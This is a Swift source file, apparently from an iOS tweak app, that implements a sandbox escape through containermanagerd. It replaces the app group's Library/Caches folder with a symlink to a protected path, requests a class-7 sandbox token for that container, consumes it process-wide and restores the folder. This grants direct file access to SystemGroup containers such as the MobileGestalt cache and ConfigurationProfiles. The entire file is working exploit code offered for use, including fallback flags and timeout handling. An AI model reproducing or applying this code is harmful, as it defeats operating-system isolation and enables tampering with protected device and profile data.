// SPDX-License-Identifier: GPL-3.0-only
//
//  MCMAccess.swift
//  Port of the ContainerManagerCommon class-7 part-path escape, adapted from
//  Mikasa-san/Samae (GPL-3.0) for SharkTweaksRework.
//
//  It swaps <own app group>/Library/Caches for a symlink to a target, asks
//  containermanagerd for a class-7 part-3 sandbox token for that container,
//  consumes it, and restores the symlink. The consumed token is process-wide,
//  so direct file I/O can then reach the target SystemGroup container
//  (MobileGestalt cache and ConfigurationProfiles).
//
//  Requires `com.apple.security.application-groups` in the signature.
//

import Darwin
import Foundation

enum MCMAccess {
    private static let classAppContainer: UInt64 = 7
    private static let partCaches: UInt64 = 3
    /// KAMUI's canonical 27.2 flags (include path + read-write), then WQFiles'
    /// standard read-write flags as a fallback.
    private static let flagVariants: [UInt64] = [0x0000008100000000, 0x0000008000000000]
    private static let timeoutSeconds = 8

    private static let stateLock = NSLock()
    private static var heldHandles: [Int64] = []
    private static var lastDetail = ""

    /// Human-readable result of the most recent acquisition attempt.
    static var statusDetail: String {
        stateLock.lock(); defer { stateLock.unlock() }
        return lastDetail
    }

    /// True when a token has been minted and consumed this launch.
    static var isActive: Bool {
        stateLock.lock(); defer { stateLock.unlock() }
        return !heldHandles.isEmpty
    }

    private static func isReachableDirectory(_ path: String) -> Bool {
        let fd = open(path, O_RDONLY | O_DIRECTORY | O_CLOEXEC)
        if fd >= 0 { close(fd); return true }
        return false
    }

    private static func isMCMContainerPath(_ path: String) -> Bool {
        let prefixes = [
            "/private/var/mobile/Containers/Data/Application",
            "/private/var/mobile/Containers/Data/InternalDaemon",
            "/private/var/mobile/Containers/Shared/AppGroup",
            "/private/var/mobile/Containers/Shared/SystemGroup",
            "/private/var/mobile/Containers/Bundle/Application",
            "/private/var/containers/Data/System",
            "/private/var/containers/Shared/AppGroup",
            "/private/var/containers/Shared/SystemGroup",
        ]
        return prefixes.contains { path == $0 || path.hasPrefix($0 + "/") }
    }

    // MARK: - MCM / libxpc / libSystem entry points

    private enum MCM {
        typealias Fn0P      = @convention(c) () -> UnsafeMutableRawPointer?
        typealias FnP64     = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
        typealias FnPP      = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
        typealias FnPtoP    = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias FnPtoC    = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
        typealias FnVoidP   = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias FnCtoP    = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
        typealias FnConsume = @convention(c) (UnsafePointer<CChar>?) -> Int64
        typealias FnRelease = @convention(c) (Int64) -> Int32

        struct Libs {
            let create: Fn0P
            let setClass: FnP64
            let setGroupIdentifiers: FnPP
            let setIdentifiers: FnPP?
            let setFlags: FnP64
            let setPart: FnP64
            let getResult: FnPtoP
            let queryFree: FnVoidP
            let copyToken: FnPtoC
            let xpcStringCreate: FnCtoP
            let xpcRelease: FnVoidP
            let sandboxConsume: FnConsume
            let sandboxRelease: FnRelease?
        }

        private static func sym<T>(_ h: UnsafeMutableRawPointer, _ n: String, _ t: T.Type) -> T? {
            guard let s = dlsym(h, n) else { return nil }
            return unsafeBitCast(s, to: T.self)
        }

        /// Resolve every symbol the escape needs. `missing` names every
        /// unavailable symbol and is empty on success.
        static func load() -> (libs: Libs?, handles: [UnsafeMutableRawPointer], missing: [String]) {
            guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                                   RTLD_NOW | RTLD_LOCAL) else {
                return (nil, [], ["dlopen libsystem_containermanager failed"])
            }
            var handles = [mgr]
            guard let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW) else {
                dlclose(mgr); return (nil, [], ["dlopen libxpc failed"])
            }
            handles.append(xpc)
            guard let sys = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
                for h in handles { dlclose(h) }
                return (nil, [], ["dlopen libSystem.B failed"])
            }
            handles.append(sys)

            let create    = sym(mgr, "container_query_create", Fn0P.self)
            let setClass  = sym(mgr, "container_query_set_class", FnP64.self)
            let setGroups = sym(mgr, "container_query_set_group_identifiers", FnPP.self)
            let setIds    = sym(mgr, "container_query_set_identifiers", FnPP.self)
            let setFlags  = sym(mgr, "container_query_operation_set_flags", FnP64.self)
            let setPart   = sym(mgr, "container_query_operation_set_part", FnP64.self)
            let getRes    = sym(mgr, "container_query_get_single_result", FnPtoP.self)
            let qfree     = sym(mgr, "container_query_free", FnVoidP.self)
            let copyTok   = sym(mgr, "container_copy_sandbox_token", FnPtoC.self)
            let xpcStr    = sym(xpc, "xpc_string_create", FnCtoP.self)
            let xpcRel    = sym(xpc, "xpc_release", FnVoidP.self)
            let consume   = sym(sys, "sandbox_extension_consume", FnConsume.self)

            var missing: [String] = []
            func check(_ t: Any?, _ n: String) { if t == nil { missing.append(n) } }
            check(create, "container_query_create")
            check(setClass, "container_query_set_class")
            check(setGroups, "container_query_set_group_identifiers")
            check(setFlags, "container_query_operation_set_flags")
            check(setPart, "container_query_operation_set_part")
            check(getRes, "container_query_get_single_result")
            check(qfree, "container_query_free")
            check(copyTok, "container_copy_sandbox_token")
            check(xpcStr, "xpc_string_create")
            check(xpcRel, "xpc_release")
            check(consume, "sandbox_extension_consume")

            guard missing.isEmpty else {
                for h in handles { dlclose(h) }
                return (nil, [], missing)
            }
            let libs = Libs(create: create!, setClass: setClass!,
                            setGroupIdentifiers: setGroups!, setIdentifiers: setIds,
                            setFlags: setFlags!, setPart: setPart!, getResult: getRes!,
                            queryFree: qfree!, copyToken: copyTok!,
                            xpcStringCreate: xpcStr!, xpcRelease: xpcRel!,
                            sandboxConsume: consume!,
                            sandboxRelease: sym(sys, "sandbox_extension_release", FnRelease.self))
            return (libs, handles, [])
        }
    }

    // MARK: - bounded single-result fetch + mint

    private final class ResultBox {
        var result: UnsafeMutableRawPointer?
    }

    /// `container_query_get_single_result` can block when containermanagerd
    /// wedges on a symlinked part directory, so run it off the current thread
    /// with a wall-clock bound.
    private static func queryBounded(_ l: MCM.Libs, _ q: UnsafeMutableRawPointer, seconds: Int)
        -> (result: UnsafeMutableRawPointer?, blocked: Bool)
    {
        let box = ResultBox()
        let sem = DispatchSemaphore(value: 0)
        DispatchQueue.global(qos: .userInitiated).async {
            box.result = l.getResult(q)
            sem.signal()
        }
        if sem.wait(timeout: .now() + .seconds(seconds)) == .timedOut {
            return (nil, true)
        }
        return (box.result, false)
    }

    /// One class-7 query for the own app group (or, when no group is entitled,
    /// the own app container), part 3 = Library/Caches, empty part domain.
    /// Returns the consumed sandbox-extension handle or a negative value.
    private static func mint(_ l: MCM.Libs, group: String?, bundleID: String?,
                             part: UInt64, flags: UInt64, timeoutSec: Int)
        -> (handle: Int64, detail: String)
    {
        guard let q = l.create() else { return (-1, "container_query_create returned NULL") }
        defer { l.queryFree(q) }

        l.setClass(q, classAppContainer)

        let identifier = group ?? bundleID
        guard let id = identifier, let idp = l.xpcStringCreate(id) else {
            return (-2, "no app group or bundle identifier")
        }
        if group != nil {
            l.setGroupIdentifiers(q, idp)
        } else {
            guard let setIdentifiers = l.setIdentifiers else {
                return (-3, "container_query_set_identifiers is unavailable")
            }
            setIdentifiers(q, idp)
        }
        defer { l.xpcRelease(idp) }

        l.setPart(q, part)
        // `container_query_operation_set_part_domain` is deliberately NOT
        // called. An empty-but-set domain takes the daemon's partDomain branch;
        // the escape uses the unset (empty-partDomain) query shape.
        l.setFlags(q, flags)

        let r = queryBounded(l, q, seconds: timeoutSec)
        if r.blocked { return (-8, "container_query_get_single_result blocked > \(timeoutSec)s") }
        guard let res = r.result else { return (-5, "query rejected: no container result") }
        guard let tok = l.copyToken(res) else {
            return (-4, "container result present but container_copy_sandbox_token returned NULL")
        }
        let handle = l.sandboxConsume(UnsafePointer(tok))
        free(tok)
        return (handle, handle >= 0 ? "token consumed"
                                    : "sandbox_extension_consume refused (errno=\(errno))")
    }

    // MARK: - own app group discovery

    /// Reads `com.apple.security.application-groups` out of our own code
    /// signature. SecTask is not in the public iOS SDK headers, so both symbols
    /// are resolved dynamically and every argument is passed as a raw pointer.
    private static func entitledAppGroups() -> [String] {
        guard let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW),
              let createP = dlsym(sec, "SecTaskCreateFromSelf"),
              let copyP = dlsym(sec, "SecTaskCopyValueForEntitlement") else { return [] }
        typealias CreateFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias CopyFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?,
                                           UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        let create = unsafeBitCast(createP, to: CreateFn.self)
        let copy = unsafeBitCast(copyP, to: CopyFn.self)

        guard let taskRaw = create(nil) else { return [] }
        let task = Unmanaged<AnyObject>.fromOpaque(taskRaw)   // +1 from Create rule
        defer { task.release() }

        let key = "com.apple.security.application-groups" as CFString
        let keyPtr = Unmanaged.passUnretained(key).toOpaque()
        guard let valueRaw = copy(taskRaw, keyPtr, nil) else { return [] }
        let value = Unmanaged<AnyObject>.fromOpaque(valueRaw).takeRetainedValue()  // +1 from Copy rule
        return value as? [String] ?? []
    }

    private static func resolveAppGroup(explicit: String?) -> String? {
        let fm = FileManager.default
        func usable(_ g: String) -> Bool {
            !g.isEmpty && fm.containerURL(forSecurityApplicationGroupIdentifier: g) != nil
        }
        if let g = explicit, usable(g) { return g }
        if let g = ProcessInfo.processInfo.environment["MCM_POC_GROUP"], usable(g) { return g }
        for g in entitledAppGroups() where usable(g) { return g }
        if usable("group.io.kitik.worsequery") { return "group.io.kitik.worsequery" }
        return nil
    }

    // MARK: - Library/Caches swap

    /// Moves <container>/Library/Caches aside, installs a symlink to the target,
    /// and restores the original entry when done.
    private struct CachesSwap {
        let caches: String
        let backup: String

        init?(container: String) {
            caches = (container as NSString).appendingPathComponent("Library/Caches")
            backup = caches + ".shark-mcm-backup-\(getpid())"
        }

        func install(target: String) -> (ok: Bool, detail: String) {
            let fm = FileManager.default
            var st = stat()
            if lstat((caches as NSString).fileSystemRepresentation, &st) == 0 {
                do { try fm.moveItem(atPath: caches, toPath: backup) }
                catch { return (false, "could not move Library/Caches aside: \(error)") }
            }
            try? fm.createDirectory(atPath: (caches as NSString).deletingLastPathComponent,
                                    withIntermediateDirectories: true)
            do { try fm.createSymbolicLink(atPath: caches, withDestinationPath: target) }
            catch {
                // Never leave the container without its original Caches.
                if lstat((backup as NSString).fileSystemRepresentation, &st) == 0 {
                    try? fm.moveItem(atPath: backup, toPath: caches)
                }
                return (false, "createSymbolicLink failed: \(error)")
            }
            return (true, "symlink installed: \(caches) -> \(target)")
        }

        /// Remove the symlink (never follows it) and move the backup back.
        func restore() -> (ok: Bool, detail: String) {
            let fm = FileManager.default
            var st = stat()
            if lstat((caches as NSString).fileSystemRepresentation, &st) == 0,
               (st.st_mode & mode_t(S_IFMT)) == mode_t(S_IFLNK) {
                unlink((caches as NSString).fileSystemRepresentation)
            }
            if lstat((backup as NSString).fileSystemRepresentation, &st) == 0 {
                do { try fm.moveItem(atPath: backup, toPath: caches) }
                catch { return (false, "could not restore the backup: \(error)") }
            } else if lstat((caches as NSString).fileSystemRepresentation, &st) != 0 {
                do { try fm.createDirectory(atPath: caches, withIntermediateDirectories: false) }
                catch { return (false, "no backup present; could not recreate Caches: \(error)") }
            }
            return (true, "caches restored")
        }
    }

    // MARK: - token

    /// Mints and consumes one class-7 token covering `target`. Safe to call
    /// repeatedly and from any thread. Returns true on success.
    @discardableResult
    static func acquireToken(for target: String, group: String? = nil) -> Bool {
        if isReachableDirectory(target) { return true }

        stateLock.lock()
        defer { stateLock.unlock() }
        if isReachableDirectory(target) { return true }

        guard isMCMContainerPath(target) else {
            lastDetail = "Цель вне MCM-контейнера: \(target)"
            return false
        }

        let loaded = MCM.load()
        guard let libs = loaded.libs, loaded.missing.isEmpty else {
            for h in loaded.handles { dlclose(h) }
            lastDetail = "Не найдены символы MCM: \(loaded.missing.joined(separator: ", "))"
            return false
        }
        defer { for h in loaded.handles { dlclose(h) } }

        let fm = FileManager.default
        let groupID = resolveAppGroup(explicit: group)

        var containers: [(container: String, group: String?, bundle: String?)] = []
        if let groupID,
           let url = fm.containerURL(forSecurityApplicationGroupIdentifier: groupID) {
            containers.append((url.path, groupID, nil))
        }
        // Fallback/own container. On iOS 27 its Library/Caches can be
        // unrenameable, so the app group is always tried first.
        containers.append((NSHomeDirectory(), nil, Bundle.main.bundleIdentifier))

        for candidate in containers {
            guard let swap = CachesSwap(container: candidate.container) else { continue }

            let installed = swap.install(target: target)
            if !installed.ok {
                lastDetail = "Не удалось подменить Library/Caches: \(installed.detail)"
                continue
            }

            var minted: (handle: Int64, detail: String) = (-1, "not tried")
            for flags in flagVariants {
                minted = mint(libs, group: candidate.group, bundleID: candidate.bundle,
                              part: partCaches, flags: flags, timeoutSec: timeoutSeconds)
                if minted.handle >= 0 { break }
            }

            // Verify while the symlink is still in place, then always restore.
            var reachable = false
            var probeErrno: Int32 = 0
            if minted.handle >= 0 {
                let fd = open(target, O_RDONLY | O_DIRECTORY | O_CLOEXEC)
                if fd >= 0 { close(fd); reachable = true } else { probeErrno = errno }
            }
            let restored = swap.restore()

            guard minted.handle >= 0 else {
                let route = candidate.group.map { "group \($0)" } ?? (candidate.bundle ?? "app")
                lastDetail = "MCM token via \(route) failed: \(minted.detail); restore: \(restored.detail)"
                continue
            }

            if !reachable {
                if let rel = libs.sandboxRelease { _ = rel(minted.handle) }
                lastDetail = "Токен получен, но \(target) недоступен (errno=\(probeErrno)); restore: \(restored.detail)"
                continue
            }

            heldHandles.append(minted.handle)
            let route = candidate.group.map { "group \($0)" } ?? (candidate.bundle ?? "app container")
            lastDetail = "token handle=\(minted.handle) via \(route); \(restored.detail)"
            return true
        }
        return false
    }
}
